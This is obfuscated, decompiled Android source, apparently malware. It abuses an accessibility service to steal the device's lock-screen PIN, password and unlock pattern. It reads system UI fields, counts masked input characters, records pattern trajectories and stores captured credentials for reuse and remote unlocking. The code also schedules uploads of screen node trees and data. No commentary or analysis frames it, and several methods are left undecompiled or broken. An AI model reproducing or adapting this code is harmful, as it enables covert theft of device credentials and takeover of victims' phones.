    /* JADX WARN: Code duplicated, block: B:128:0x01ea A[Catch: Exception -> 0x023f, TryCatch #0 {Exception -> 0x023f, blocks: (B:3:0x0002, B:114:0x0193, B:117:0x019a, B:120:0x01a2, B:122:0x01aa, B:136:0x0238, B:124:0x01db, B:126:0x01e3, B:128:0x01ea, B:130:0x01f2, B:131:0x01fa, B:133:0x0202, B:134:0x020a, B:135:0x020d, B:137:0x023b, B:138:0x023e, B:12:0x0016, B:15:0x0025, B:17:0x0029, B:19:0x0031, B:22:0x0039, B:23:0x003e, B:25:0x0044, B:27:0x0050, B:33:0x005b, B:35:0x0066, B:37:0x0076, B:40:0x007e, B:42:0x0085, B:56:0x00be, B:45:0x008c, B:47:0x0092, B:50:0x0099, B:52:0x00a7, B:54:0x00b7, B:57:0x00c1, B:63:0x00cf, B:64:0x00e1, B:66:0x00e7, B:68:0x00fa, B:70:0x0107, B:86:0x0145, B:73:0x010e, B:75:0x0114, B:80:0x011f, B:82:0x012d, B:84:0x013d, B:88:0x014a, B:90:0x0150, B:94:0x0159, B:96:0x015f, B:105:0x0175, B:104:0x0173, B:108:0x017b, B:109:0x017f, B:111:0x0185, B:60:0x00c7), top: B:141:0x0002, inners: #1 }] */
    /* JADX WARN: Code duplicated, block: B:130:0x01f2 A[Catch: Exception -> 0x023f, TryCatch #0 {Exception -> 0x023f, blocks: (B:3:0x0002, B:114:0x0193, B:117:0x019a, B:120:0x01a2, B:122:0x01aa, B:136:0x0238, B:124:0x01db, B:126:0x01e3, B:128:0x01ea, B:130:0x01f2, B:131:0x01fa, B:133:0x0202, B:134:0x020a, B:135:0x020d, B:137:0x023b, B:138:0x023e, B:12:0x0016, B:15:0x0025, B:17:0x0029, B:19:0x0031, B:22:0x0039, B:23:0x003e, B:25:0x0044, B:27:0x0050, B:33:0x005b, B:35:0x0066, B:37:0x0076, B:40:0x007e, B:42:0x0085, B:56:0x00be, B:45:0x008c, B:47:0x0092, B:50:0x0099, B:52:0x00a7, B:54:0x00b7, B:57:0x00c1, B:63:0x00cf, B:64:0x00e1, B:66:0x00e7, B:68:0x00fa, B:70:0x0107, B:86:0x0145, B:73:0x010e, B:75:0x0114, B:80:0x011f, B:82:0x012d, B:84:0x013d, B:88:0x014a, B:90:0x0150, B:94:0x0159, B:96:0x015f, B:105:0x0175, B:104:0x0173, B:108:0x017b, B:109:0x017f, B:111:0x0185, B:60:0x00c7), top: B:141:0x0002, inners: #1 }] */
    /* JADX WARN: Code duplicated, block: B:133:0x0202 A[Catch: Exception -> 0x023f, TryCatch #0 {Exception -> 0x023f, blocks: (B:3:0x0002, B:114:0x0193, B:117:0x019a, B:120:0x01a2, B:122:0x01aa, B:136:0x0238, B:124:0x01db, B:126:0x01e3, B:128:0x01ea, B:130:0x01f2, B:131:0x01fa, B:133:0x0202, B:134:0x020a, B:135:0x020d, B:137:0x023b, B:138:0x023e, B:12:0x0016, B:15:0x0025, B:17:0x0029, B:19:0x0031, B:22:0x0039, B:23:0x003e, B:25:0x0044, B:27:0x0050, B:33:0x005b, B:35:0x0066, B:37:0x0076, B:40:0x007e, B:42:0x0085, B:56:0x00be, B:45:0x008c, B:47:0x0092, B:50:0x0099, B:52:0x00a7, B:54:0x00b7, B:57:0x00c1, B:63:0x00cf, B:64:0x00e1, B:66:0x00e7, B:68:0x00fa, B:70:0x0107, B:86:0x0145, B:73:0x010e, B:75:0x0114, B:80:0x011f, B:82:0x012d, B:84:0x013d, B:88:0x014a, B:90:0x0150, B:94:0x0159, B:96:0x015f, B:105:0x0175, B:104:0x0173, B:108:0x017b, B:109:0x017f, B:111:0x0185, B:60:0x00c7), top: B:141:0x0002, inners: #1 }] */
    /* JADX WARN: Code duplicated, block: B:169:0x020a A[SYNTHETIC] */
    private final void kdp() {
        AccessibilityNodeInfo rootInActiveWindow;
        int iIntValue;
        List<String> list;
        int size;
        List<String> list2;
        List<String> list3;
        String string;
        String string2;
        String string3;
        String string4;
        try {
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw == null) {
                return;
            }
            try {
                rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
            } catch (Exception unused) {
                rootInActiveWindow = null;
            }
            if (rootInActiveWindow == null) {
                return;
            }
            try {
                if (I0.aatfw.ayvgesiiaw() && isDeviceLocked) {
                    List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = rootInActiveWindow.findAccessibilityNodeInfosByViewId("com.android.systemui:id/colorSimpleLock");
                    if (listFindAccessibilityNodeInfosByViewId != null && !listFindAccessibilityNodeInfosByViewId.isEmpty()) {
                        iIntValue = -1;
                        for (AccessibilityNodeInfo accessibilityNodeInfo : listFindAccessibilityNodeInfosByViewId) {
                            CharSequence contentDescription = accessibilityNodeInfo.getContentDescription();
                            if (contentDescription == null || (string3 = contentDescription.toString()) == null) {
                                string3 = BuildConfig.FLAVOR;
                            }
                            MatchResult matchResultFind$default = Regex.find$default(new Regex("已输入\\s*(\\d+)\\s*个"), string3, 0, 2, null);
                            if (matchResultFind$default != null) {
                                Integer intOrNull = StringsKt.toIntOrNull(matchResultFind$default.getGroupValues().get(1));
                                iIntValue = intOrNull != null ? intOrNull.intValue() : -1;
                            }
                            if (iIntValue < 0) {
                                int childCount = accessibilityNodeInfo.getChildCount();
                                for (int i = 0; i < childCount; i++) {
                                    AccessibilityNodeInfo child = accessibilityNodeInfo.getChild(i);
                                    if (child != null) {
                                        CharSequence contentDescription2 = child.getContentDescription();
                                        if (contentDescription2 == null || (string4 = contentDescription2.toString()) == null) {
                                            string4 = BuildConfig.FLAVOR;
                                        }
                                        ipqqmsqdba(child);
                                        MatchResult matchResultFind$default2 = Regex.find$default(new Regex("已输入\\s*(\\d+)\\s*个"), string4, 0, 2, null);
                                        if (matchResultFind$default2 != null) {
                                            Integer intOrNull2 = StringsKt.toIntOrNull(matchResultFind$default2.getGroupValues().get(1));
                                            if (intOrNull2 != null) {
                                                iIntValue = intOrNull2.intValue();
                                                break;
                                            } else {
                                                iIntValue = -1;
                                                break;
                                            }
                                        }
                                    }
                                }
                            }
                            ipqqmsqdba(accessibilityNodeInfo);
                            if (iIntValue >= 0) {
                                break;
                            }
                        }
                    } else {
                        iIntValue = eoowdtybt(rootInActiveWindow);
                    }
                } else {
                    iIntValue = -1;
                }
                if (iIntValue < 0) {
                    Iterator it = CollectionsKt.listOf((Object[]) new String[]{"com.android.settings:id/passwordinput", "com.android.settings:id/password_entry", "com.android.settings:id/pinEntry"}).iterator();
                    while (it.hasNext()) {
                        List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId2 = rootInActiveWindow.findAccessibilityNodeInfosByViewId((String) it.next());
                        Intrinsics.checkNotNull(listFindAccessibilityNodeInfosByViewId2);
                        if (!listFindAccessibilityNodeInfosByViewId2.isEmpty()) {
                            AccessibilityNodeInfo accessibilityNodeInfo2 = listFindAccessibilityNodeInfosByViewId2.get(0);
                            int childCount2 = accessibilityNodeInfo2.getChildCount();
                            for (int i2 = 0; i2 < childCount2; i2++) {
                                AccessibilityNodeInfo child2 = accessibilityNodeInfo2.getChild(i2);
                                if (child2 != null) {
                                    CharSequence contentDescription3 = child2.getContentDescription();
                                    String str = (contentDescription3 == null || (string2 = contentDescription3.toString()) == null) ? BuildConfig.FLAVOR : string2;
                                    ipqqmsqdba(child2);
                                    MatchResult matchResultFind$default3 = Regex.find$default(new Regex("已输入\\s*(\\d+)\\s*个"), str, 0, 2, null);
                                    if (matchResultFind$default3 != null) {
                                        Integer intOrNull3 = StringsKt.toIntOrNull(matchResultFind$default3.getGroupValues().get(1));
                                        if (intOrNull3 != null) {
                                            iIntValue = intOrNull3.intValue();
                                            break;
                                        } else {
                                            iIntValue = -1;
                                            break;
                                        }
                                    }
                                }
                            }
                            if (iIntValue < 0) {
                                CharSequence text = accessibilityNodeInfo2.getText();
                                if (text == null || (string = text.toString()) == null) {
                                    string = BuildConfig.FLAVOR;
                                }
                                int i3 = 0;
                                for (int i4 = 0; i4 < string.length(); i4++) {
                                    char cCharAt = string.charAt(i4);
                                    if (cCharAt == 8226 || cCharAt == 9679 || cCharAt == '*' || cCharAt == 9675) {
                                        i3++;
                                    }
                                }
                                if (i3 > 0) {
                                    iIntValue = i3;
                                }
                            }
                            Iterator<T> it2 = listFindAccessibilityNodeInfosByViewId2.iterator();
                            while (it2.hasNext()) {
                                aatfw.ipqqmsqdba((AccessibilityNodeInfo) it2.next());
                            }
                            if (iIntValue >= 0) {
                                break;
                            }
                        }
                    }
                }
                ipqqmsqdba(rootInActiveWindow);
                if (iIntValue < 0) {
                    return;
                }
                int i5 = iIntValue - lastIndicatorCount;
                if (i5 == 1) {
                    List<String> list4 = capturedPassword;
                    if (iIntValue > list4.size()) {
                        X9.aatfw.abwuff(TAG, "指示器推断:count=" + iIntValue + " 已捕获=" + list4.size() + " 补0");
                        cnuu("0", false, "indicator_infer", null);
                    } else if (i5 < 0) {
                        list = capturedPassword;
                        if (iIntValue < list.size()) {
                            size = list.size() - iIntValue;
                            for (int i6 = 0; i6 < size; i6++) {
                                list2 = capturedPassword;
                                if (!list2.isEmpty()) {
                                    list2.remove(list2.size() - 1);
                                }
                                list3 = clickBuffer;
                                if (!list3.isEmpty()) {
                                    list3.remove(list3.size() - 1);
                                }
                            }
                            X9.aatfw.abwuff(TAG, "指示器推断:删除" + size + "位 余=" + CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62));
                        }
                    }
                } else if (i5 < 0) {
                    list = capturedPassword;
                    if (iIntValue < list.size()) {
                        size = list.size() - iIntValue;
                        while (i6 < size) {
                            list2 = capturedPassword;
                            if (!list2.isEmpty()) {
                                list2.remove(list2.size() - 1);
                            }
                            list3 = clickBuffer;
                            if (!list3.isEmpty()) {
                                list3.remove(list3.size() - 1);
                            }
                        }
                        X9.aatfw.abwuff(TAG, "指示器推断:删除" + size + "位 余=" + CollectionsKt.ajtwyktop(capturedPassword, BuildConfig.FLAVOR, null, null, null, 62));
                    }
                }
                lastIndicatorCount = iIntValue;
            } catch (Throwable th) {
                ipqqmsqdba(rootInActiveWindow);
                throw th;
            }
        } catch (Exception unused2) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void kgrjo() {
        AccessibilityNodeInfo rootInActiveWindow;
        String string;
        int length;
        String string2;
        try {
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw != null && (rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow()) != null) {
                CharSequence packageName = rootInActiveWindow.getPackageName();
                String str = BuildConfig.FLAVOR;
                if (packageName == null || (string = packageName.toString()) == null) {
                    string = BuildConfig.FLAVOR;
                }
                if (!hmosw(string)) {
                    ipqqmsqdba(rootInActiveWindow);
                    return;
                }
                AccessibilityNodeInfo accessibilityNodeInfoEqxi = eqxi(rootInActiveWindow);
                if (accessibilityNodeInfoEqxi != null) {
                    CharSequence text = accessibilityNodeInfoEqxi.getText();
                    if (text != null && (string2 = text.toString()) != null) {
                        str = string2;
                    }
                    length = 0;
                    for (int i = 0; i < str.length(); i++) {
                        char cCharAt = str.charAt(i);
                        if (cCharAt == 8226 || cCharAt == 9679 || cCharAt == 11044 || cCharAt == '*' || cCharAt == 65106) {
                            length++;
                        }
                    }
                    if (length <= 0) {
                        length = str.length();
                    }
                    if (accessibilityNodeInfoEqxi != rootInActiveWindow) {
                        ipqqmsqdba(accessibilityNodeInfoEqxi);
                    }
                } else {
                    length = -1;
                }
                ipqqmsqdba(rootInActiveWindow);
                if (length >= 0) {
                    handler.post(new wscngmbz(length, 1));
                }
            }
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void kjm(int i) {
        if (i > lastTreePasswordLen && i > 0) {
            if (System.currentTimeMillis() - lastKeyPressTime < TREE_READ_MIN_INTERVAL_MS) {
                lastTreePasswordLen = i;
                return;
            }
            C0001aatfw c0001aatfw = pendingCipherData;
            String strAp = c0001aatfw != null ? c0001aatfw.ap() : null;
            if (strAp == null || strAp.length() <= 0 || StringsKt.afiwz(strAp, "*") || strAp.length() < i) {
                int i2 = i - lastTreePasswordLen;
                for (int i3 = 0; i3 < i2; i3++) {
                    capturedPassword.add("*");
                }
            }
        }
        lastTreePasswordLen = i;
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX WARN: Code duplicated, block: B:71:0x0111  */
    /* JADX WARN: Code duplicated, block: B:78:0x0127 A[LOOP:3: B:76:0x0121->B:78:0x0127, LOOP_END] */
    /* JADX WARN: Code restructure failed: missing block: B:80:0x0138, code lost:
    
        if ((!r6.isEmpty()) == true) goto L81;
     */
    /*
        Code decompiled incorrectly, please refer to instructions dump.
        To view partially-correct add '--show-bad-code' argument
    */
    public final void kqgctmk() {
        /*
            Method dump skipped, instruction units count: 644
            To view this dump add '--comments-level debug' option
        */
        throw new UnsupportedOperationException("Method not decompiled: com.wave.zero.flow.features.credential.aatfw.kqgctmk():void");
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void krvzmanp() {
        try {
            C0439ii.cvqmcfqz(C0439ii.aatfw, false, 1, null);
            pendingOverlayCreation = false;
            aatfw.ecwq();
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ksbrqcuw() {
        try {
            C0439ii.cvqmcfqz(C0439ii.aatfw, false, 1, null);
            pendingOverlayCreation = false;
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void kuxwt() {
        try {
            C0439ii.cvqmcfqz(C0439ii.aatfw, false, 1, null);
            pendingOverlayCreation = false;
        } catch (Exception unused) {
        }
    }

    private final void kvhfup(JSONObject data) {
        BuildersKt__Builders_commonKt.launch$default(scope, Dispatchers.getIO(), null, new aqgh(data, null), 2, null);
    }

    private final void kviuxawlfn(AccessibilityNodeInfo root, String pkg, String reason) {
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (jCurrentTimeMillis - lastNodeTreeUploadTime < NODE_TREE_UPLOAD_INTERVAL) {
            return;
        }
        lastNodeTreeUploadTime = jCurrentTimeMillis;
        BuildersKt__Builders_commonKt.launch$default(scope, Dispatchers.getIO(), null, new atann(root, reason, pkg, null), 2, null);
    }

    private final boolean kvko(C0001aatfw cipher, boolean userAuthenticated) {
        String strAp;
        String strAp2;
        if (Intrinsics.areEqual(cipher.ajtwyktop(), QUALITY_PATTERN)) {
            List<Integer> listAklt = cipher.aklt();
            return listAklt != null && listAklt.size() >= 4;
        }
        String strAp3 = cipher.ap();
        if (strAp3 != null && strAp3.length() != 0) {
            Regex regex = REGEX_MASK_CHARS_VALIDATE;
            String str = BuildConfig.FLAVOR;
            String strReplace = regex.replace(strAp3, BuildConfig.FLAVOR);
            X9 x9 = X9.aatfw;
            x9.abwuff(TAG, "校验: raw=" + strAp3 + "(" + strAp3.length() + "位) clean=" + strReplace + "(" + strReplace.length() + "位) confirmed=" + userAuthenticated);
            if (strReplace.length() >= 4) {
                if (!Intrinsics.areEqual(strReplace, strAp3)) {
                    cipher.atann(strReplace);
                }
                if (!userAuthenticated) {
                    C0001aatfw c0001aatfwFpistwzdj = fpistwzdj(true);
                    if (c0001aatfwFpistwzdj != null && (strAp2 = c0001aatfwFpistwzdj.ap()) != null && strAp2.length() != 0) {
                        String strAp4 = c0001aatfwFpistwzdj.ap();
                        if (strAp4 == null) {
                            strAp4 = BuildConfig.FLAVOR;
                        }
                        if (!Intrinsics.areEqual(strAp4, strReplace) && StringsKt.bidzel(strAp4, strReplace)) {
                            x9.abwuff(TAG, "疑似不完整采集: saved=" + strAp4.length() + "位 new=" + strReplace.length() + "位");
                            return false;
                        }
                    }
                    C0001aatfw c0001aatfwFpistwzdj2 = fpistwzdj(false);
                    if (c0001aatfwFpistwzdj2 != null && (strAp = c0001aatfwFpistwzdj2.ap()) != null && strAp.length() != 0) {
                        String strAp5 = c0001aatfwFpistwzdj2.ap();
                        if (strAp5 != null) {
                            str = strAp5;
                        }
                        if (!Intrinsics.areEqual(str, strReplace) && StringsKt.bidzel(str, strReplace)) {
                            x9.abwuff(TAG, "疑似不完整采集: saved=" + str.length() + "位 new=" + strReplace.length() + "位");
                            return false;
                        }
                    }
                }
            }
        }
    }

    public static /* synthetic */ boolean kvksi(aatfw aatfwVar, C0001aatfw c0001aatfw, boolean z2, int i, Object obj) {
        if ((i & 2) != 0) {
            z2 = false;
        }
        return aatfwVar.kvko(c0001aatfw, z2);
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX WARN: Can't wrap try/catch for region: R(2:62|41) */
    /* JADX WARN: Can't wrap try/catch for region: R(7:16|60|31|(1:39)|(2:62|41)|42|(6:46|(2:50|(1:52))|53|26|(1:28)(1:54)|56)(2:44|45)) */
    /* JADX WARN: Code duplicated, block: B:28:0x0074  */
    /* JADX WARN: Code duplicated, block: B:54:0x010e  */
    /* JADX WARN: Code duplicated, block: B:7:0x0013  */
    /* JADX WARN: Code restructure failed: missing block: B:21:0x0063, code lost:
    
        if (kotlinx.coroutines.DelayKt.delay(800, r0) == r1) goto L56;
     */
    /* JADX WARN: Code restructure failed: missing block: B:29:0x0084, code lost:
    
        if (kotlinx.coroutines.DelayKt.delay(com.wave.zero.flow.features.credential.aatfw.TREE_READ_MIN_INTERVAL_MS, r0) == r1) goto L56;
     */
    /* JADX WARN: Code restructure failed: missing block: B:33:0x008d, code lost:
    
        r8 = null;
     */
    /* JADX WARN: Code restructure failed: missing block: B:55:0x012f, code lost:
    
        if (kotlinx.coroutines.DelayKt.delay(700, r0) == r1) goto L56;
     */
    /* JADX WARN: Unsupported multi-entry loop pattern (BACK_EDGE: B:29:0x0084 -> B:60:0x0088). Please report as a decompilation issue!!! */
    /*
        Code decompiled incorrectly, please refer to instructions dump.
        To view partially-correct add '--show-bad-code' argument
    */
    public final java.lang.Object kxwbqcz(android.content.Context r14, kotlin.coroutines.Continuation<? super kotlin.Unit> r15) {
        /*
            Method dump skipped, instruction units count: 309
            To view this dump add '--comments-level debug' option
        */
        throw new UnsupportedOperationException("Method not decompiled: com.wave.zero.flow.features.credential.aatfw.kxwbqcz(android.content.Context, kotlin.coroutines.Continuation):java.lang.Object");
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void kyzioagq() {
        PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
        if (platformAssistDaemonAfiwz != null) {
            platformAssistDaemonAfiwz.nvgjhysc();
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void lccfc() {
        PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
        if (platformAssistDaemonAfiwz != null) {
            platformAssistDaemonAfiwz.nvgjhysc();
        }
    }

    public final void cvgpnki(List<Integer> pattern, List<? extends Point> screenPoints, Rect patternBoundsInScreen, Rect patternBoundsInParent) {
        Intrinsics.checkNotNullParameter(pattern, "pattern");
        X9.aatfw.abwuff(TAG, "轨迹缓存 n=" + pattern.size() + " s=" + CollectionsKt.ajtwyktop(pattern, ",", null, null, null, 62));
        pendingCipherData = new C0001aatfw(QUALITY_PATTERN, CollectionsKt.ajtwyktop(pattern, ",", null, null, null, 62), pattern, screenPoints, true, System.currentTimeMillis(), patternBoundsInScreen, patternBoundsInParent, null, 256, null);
        Iterator<T> it = pendingPatternCheckRunnables.iterator();
        while (it.hasNext()) {
            handler.removeCallbacks((Runnable) it.next());
        }
        pendingPatternCheckRunnables.clear();
    }

    public final void cvqmcfqz(List<Integer> pattern, boolean isLockScreen) {
        Intrinsics.checkNotNullParameter(pattern, "pattern");
        if (pattern.isEmpty()) {
            return;
        }
        X9.aatfw.abwuff(TAG, "安全界面轨迹缓存 n=" + pattern.size() + " s=" + CollectionsKt.ajtwyktop(pattern, ",", null, null, null, 62));
        pendingCipherData = new C0001aatfw(QUALITY_PATTERN, CollectionsKt.ajtwyktop(pattern, ",", null, null, null, 62), pattern, null, isLockScreen, System.currentTimeMillis(), null, null, null, 456, null);
    }

    public final void dib() {
        try {
            CoroutineScopeKt.cancel$default(scope, null, 1, null);
            scope = CoroutineScopeKt.CoroutineScope(SupervisorKt.SupervisorJob$default((Job) null, 1, (Object) null).plus(Dispatchers.getIO()));
        } catch (Exception unused) {
        }
        kajcpikhkc();
        gmkcrjkwb();
        Runnable runnable = retryCaptureRunnable;
        if (runnable != null) {
            handler.removeCallbacks(runnable);
        }
        retryCaptureRunnable = null;
        promptLaunchPending.set(false);
    }

    public final void dixuwxfg() {
        fpekqu().edit().remove(KEY_CIPHER_HISTORY).apply();
        X9.aatfw.abwuff(TAG, "密码历史已清除");
    }

    public final boolean dtpkomnrf() {
        boolean z2;
        AccessibilityNodeInfo root;
        CharSequence packageName;
        try {
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw == null) {
                return false;
            }
            List<AccessibilityWindowInfo> windows = platformAssistDaemonFxjvw.getWindows();
            if (windows == null || windows.isEmpty()) {
                z2 = false;
            } else {
                Iterator<T> it = windows.iterator();
                while (it.hasNext()) {
                    String string = null;
                    try {
                        root = ((AccessibilityWindowInfo) it.next()).getRoot();
                    } catch (Exception unused) {
                        root = null;
                    }
                    if (root != null && (packageName = root.getPackageName()) != null) {
                        string = packageName.toString();
                    }
                    aatfw aatfwVar = aatfw;
                    aatfwVar.ipqqmsqdba(root);
                    if (aatfwVar.hmosw(string)) {
                        z2 = true;
                    }
                }
                z2 = false;
            }
            cachedHasPasswordWindow = z2;
            cachedHasPasswordWindowAt = System.currentTimeMillis();
            return z2;
        } catch (Exception unused2) {
            return false;
        }
    }

    public final boolean dusfpszfdb(boolean userAuthenticated) {
        return dvjqq(userAuthenticated);
    }

    public final void dwecizibl(boolean isLockScreen) {
        fpekqu().edit().remove(isLockScreen ? KEY_LOCK_CIPHER : KEY_DEVICE_CIPHER).apply();
    }

    public final void dzlvh() {
        isSystemPasswordMonitoring = false;
        passwordPageDetected = false;
        cachedHasPasswordWindow = false;
        cachedHasPasswordWindowAt = 0L;
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        if (platformAssistDaemonFxjvw != null) {
            platformAssistDaemonFxjvw.qbob();
        }
        kajcpikhkc();
        gmkcrjkwb();
        capturedPassword.clear();
        capturedPasswordHasMixedChars = false;
        clickBuffer.clear();
        clickBufferHasMixed = false;
        lastPinFieldClearTime = 0L;
        textSnapshots.clear();
        snapshotFrozen = false;
        pendingOverlayCreation = false;
        activePatternViewId = null;
        Runnable runnable = pendingOverlayRunnable;
        if (runnable != null) {
            handler.removeCallbacks(runnable);
        }
        pendingOverlayRunnable = null;
        Runnable runnable2 = pendingClearCheckRunnable;
        if (runnable2 != null) {
            handler.removeCallbacks(runnable2);
        }
        pendingClearCheckRunnable = null;
        patternOverlayReplayDone = false;
        Iterator<T> it = pendingPatternCheckRunnables.iterator();
        while (it.hasNext()) {
            handler.removeCallbacks((Runnable) it.next());
        }
        pendingPatternCheckRunnables.clear();
        Iterator<T> it2 = pendingUseCredentialRunnables.iterator();
        while (it2.hasNext()) {
            handler.removeCallbacks((Runnable) it2.next());
        }
        pendingUseCredentialRunnables.clear();
        handler.post(new cgdldbywkz(11));
    }

    public final void efbt(boolean force) {
        Context contextFejsdf = fejsdf();
        if (contextFejsdf != null) {
            C0466ja.aatfw.aatfw(contextFejsdf);
        }
        if (!isSystemPasswordMonitoring || force) {
            if (isRemoteUnlocking) {
                X9.aatfw.abwuff(TAG, "远程解锁中 跳过启用监控");
                return;
            }
            X9.aatfw.afsjusblk(TAG, "启用输入监控");
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw != null) {
                platformAssistDaemonFxjvw.qbzr();
            }
            isSystemPasswordMonitoring = true;
            useCredentialButtonClicked = false;
            useCredentialClickLoopRunning = false;
            passwordPageDetected = false;
            pendingOverlayCreation = false;
            Runnable runnable = pendingOverlayRunnable;
            if (runnable != null) {
                handler.removeCallbacks(runnable);
            }
            pendingOverlayRunnable = null;
            lastNoPatternLogPkg = BuildConfig.FLAVOR;
            capturedPassword.clear();
            capturedPasswordHasMixedChars = false;
            clickBuffer.clear();
            clickBufferHasMixed = false;
            textSnapshots.clear();
            snapshotFrozen = false;
            lastTreePasswordLen = 0;
            lastHoveredKey = null;
            confirmedKeyCount = 0;
            cachedPinKeyBounds = null;
            lastCapturedPinKey = null;
            lastCapturedPinBounds = null;
            lastPinFieldClearTime = 0L;
            handler.post(new cgdldbywkz(10));
            Iterator<T> it = pendingPatternCheckRunnables.iterator();
            while (it.hasNext()) {
                handler.removeCallbacks((Runnable) it.next());
            }
            pendingPatternCheckRunnables.clear();
            long[] jArr = {PASSWORD_PAGE_DISMISS_DEBOUNCE, 1500};
            for (int i = 0; i < 2; i++) {
                long j = jArr[i];
                adwzbugqk adwzbugqkVar = new adwzbugqk();
                pendingPatternCheckRunnables.add(adwzbugqkVar);
                handler.postDelayed(adwzbugqkVar, j);
            }
        }
    }

    public final void eyklu() {
        X9.aatfw.afsjusblk(TAG, "========== 强制关闭所有密码捕获 ==========");
        manualStopped = true;
        Runnable runnable = retryCaptureRunnable;
        if (runnable != null) {
            handler.removeCallbacks(runnable);
        }
        retryCaptureRunnable = null;
        promptGeneration.incrementAndGet();
        promptLaunchPending.set(false);
        isConfirmDeviceActivityRunning = false;
        dzlvh();
    }

    public final boolean eyn() {
        return biometricAuthReported;
    }

    public final boolean ezgcls() {
        return cachedHasPasswordWindow;
    }

    public final JSONArray fbybagv() {
        try {
            String string = fpekqu().getString(KEY_CIPHER_HISTORY, null);
            if (string != null) {
                String strDvznmrkvm = aatfw.dvznmrkvm(string);
                JSONArray jSONArray = strDvznmrkvm != null ? new JSONArray(strDvznmrkvm) : null;
                if (jSONArray != null) {
                    return jSONArray;
                }
            }
            return new JSONArray();
        } catch (Exception unused) {
            return new JSONArray();
        }
    }

    public final boolean ffwidxawdd() {
        return manualStopped;
    }

    public final boolean ffxhxfettt() {
        return patternOverlayReplayDone;
    }

    public final boolean fgxivodr() {
        return pendingOverlayCreation;
    }

    public final synchronized C0001aatfw fpistwzdj(boolean isLockScreen) {
        C0001aatfw c0001aatfw;
        ArrayList arrayList;
        ArrayList arrayList2;
        ArrayList arrayList3;
        try {
            String string = fpekqu().getString(isLockScreen ? KEY_LOCK_CIPHER : KEY_DEVICE_CIPHER, null);
            if (string == null) {
                return null;
            }
            try {
                String strDvznmrkvm = dvznmrkvm(string);
                if (strDvznmrkvm == null) {
                    return null;
                }
                JSONObject jSONObject = new JSONObject(strDvznmrkvm);
                String strOptString = jSONObject.optString("cipherGradeCode");
                Intrinsics.checkNotNullExpressionValue(strOptString, "optString(...)");
                String strOptString2 = jSONObject.optString("textCipher");
                String str = strOptString2.length() == 0 ? null : strOptString2;
                JSONArray jSONArrayOptJSONArray = jSONObject.optJSONArray("patternCipher");
                if (jSONArrayOptJSONArray != null) {
                    IntRange intRangeUntil = RangesKt.until(0, jSONArrayOptJSONArray.length());
                    ArrayList arrayList4 = new ArrayList(CollectionsKt.afsjusblk(intRangeUntil));
                    Iterator<Integer> it = intRangeUntil.iterator();
                    while (it.hasNext()) {
                        arrayList4.add(Integer.valueOf(jSONArrayOptJSONArray.getInt(((IntIterator) it).nextInt())));
                    }
                    arrayList = arrayList4;
                } else {
                    arrayList = null;
                }
                JSONArray jSONArrayOptJSONArray2 = jSONObject.optJSONArray("patternScreenPoints");
                if (jSONArrayOptJSONArray2 != null) {
                    IntRange intRangeUntil2 = RangesKt.until(0, jSONArrayOptJSONArray2.length());
                    arrayList2 = new ArrayList(CollectionsKt.afsjusblk(intRangeUntil2));
                    Iterator<Integer> it2 = intRangeUntil2.iterator();
                    while (it2.hasNext()) {
                        JSONArray jSONArray = jSONArrayOptJSONArray2.getJSONArray(((IntIterator) it2).nextInt());
                        arrayList2.add(new Point(jSONArray.getInt(0), jSONArray.getInt(1)));
                    }
                } else {
                    arrayList2 = null;
                }
                boolean zOptBoolean = jSONObject.optBoolean("isLocked");
                long jOptLong = jSONObject.optLong("captureTime");
                JSONObject jSONObjectOptJSONObject = jSONObject.optJSONObject("boundsInScreen");
                Rect rect = jSONObjectOptJSONObject != null ? new Rect(jSONObjectOptJSONObject.optInt("left"), jSONObjectOptJSONObject.optInt("top"), jSONObjectOptJSONObject.optInt("right"), jSONObjectOptJSONObject.optInt("bottom")) : null;
                JSONObject jSONObjectOptJSONObject2 = jSONObject.optJSONObject("boundsInParent");
                Rect rect2 = jSONObjectOptJSONObject2 != null ? new Rect(jSONObjectOptJSONObject2.optInt("left"), jSONObjectOptJSONObject2.optInt("top"), jSONObjectOptJSONObject2.optInt("right"), jSONObjectOptJSONObject2.optInt("bottom")) : null;
                JSONArray jSONArrayOptJSONArray3 = jSONObject.optJSONArray("touchCipher");
                if (jSONArrayOptJSONArray3 != null) {
                    IntRange intRangeUntil3 = RangesKt.until(0, jSONArrayOptJSONArray3.length());
                    ArrayList arrayList5 = new ArrayList(CollectionsKt.afsjusblk(intRangeUntil3));
                    Iterator<Integer> it3 = intRangeUntil3.iterator();
                    while (it3.hasNext()) {
                        JSONArray jSONArray2 = jSONArrayOptJSONArray3.getJSONArray(((IntIterator) it3).nextInt());
                        arrayList5.add(CollectionsKt.listOf((Object[]) new Float[]{Float.valueOf((float) jSONArray2.getDouble(0)), Float.valueOf((float) jSONArray2.getDouble(1))}));
                        jSONArrayOptJSONArray3 = jSONArrayOptJSONArray3;
                    }
                    arrayList3 = arrayList5;
                } else {
                    arrayList3 = null;
                }
